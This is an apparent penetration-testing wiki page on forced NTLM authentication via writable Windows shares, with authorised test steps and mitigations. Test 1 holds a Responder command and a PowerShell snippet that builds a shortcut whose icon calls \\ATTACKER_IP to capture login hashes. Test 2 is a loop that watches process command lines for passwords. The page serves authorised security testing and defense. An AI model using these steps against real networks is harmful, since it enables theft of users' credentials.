[Home](../README.md) / [Windows privilege escalation](README.md) / Windows: Other techniques

# Attacks that need a user

| Reference | Details |
|---|---|
| **Summary** | Files on a writable share make other users send their login hash. |
| **Impact** | Disclosure of NTLM challenge responses, which can be tested offline or relayed. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-732](https://cwe.mitre.org/data/definitions/732.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | Responder, Hashcat |
| **Remediation** | Remove write access to shared folders and block outgoing SMB. |
| **Practice** | 2 step-by-step tests |

## What it is

Windows Explorer loads icons when a folder opens. If an icon points to another host, Explorer connects to it and sends an NTLM response. Only write access to a visited folder is needed. Updates have changed the behavior of some file types, so results differ between versions.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Check a writable share</b></summary>

**Goal:** Prove that a writable share exposes other users.

**Method:** Place a shortcut that points to your test machine, with approval.

**Steps**

1. Confirm write access with an empty text file, then delete it.
2. Agree on the folder and time with the client.
3. Start a listener on your machine:

```bash
sudo responder -I eth0
```

4. Create a shortcut whose icon points to your machine:

```powershell
$w = New-Object -ComObject WScript.Shell
$s = $w.CreateShortcut("C:\Test\test.lnk")
$s.TargetPath = "C:\Windows\notepad.exe"
$s.IconLocation = "\\ATTACKER_IP\share\icon.ico"
$s.Save()
```

5. Copy it to the folder and open the folder with a test account.
6. Record the user name and the time. Remove the file at once.

</details>

<details>
<summary><b>Test 2: Watch for passwords in processes</b></summary>

**Goal:** Find scheduled commands that contain passwords.

**Method:** Compare the list of command lines over time.

**Steps**

1. Run this for the agreed time:

```powershell
while($true){ $a=Get-CimInstance Win32_Process | Select -Expand CommandLine; Start-Sleep 1; $b=Get-CimInstance Win32_Process | Select -Expand CommandLine; Compare-Object $a $b }
```

2. Stop it with `Ctrl+C` and mask any password you record.

</details>

## Mitigation

- Remove write access for large groups.
- Block outgoing SMB at the firewall and limit NTLM.
- Require SMB signing.

---

Previous: [Restricted desktop breakout](21-restricted-desktop.md) | Next: [Other techniques](23-misc-techniques.md)
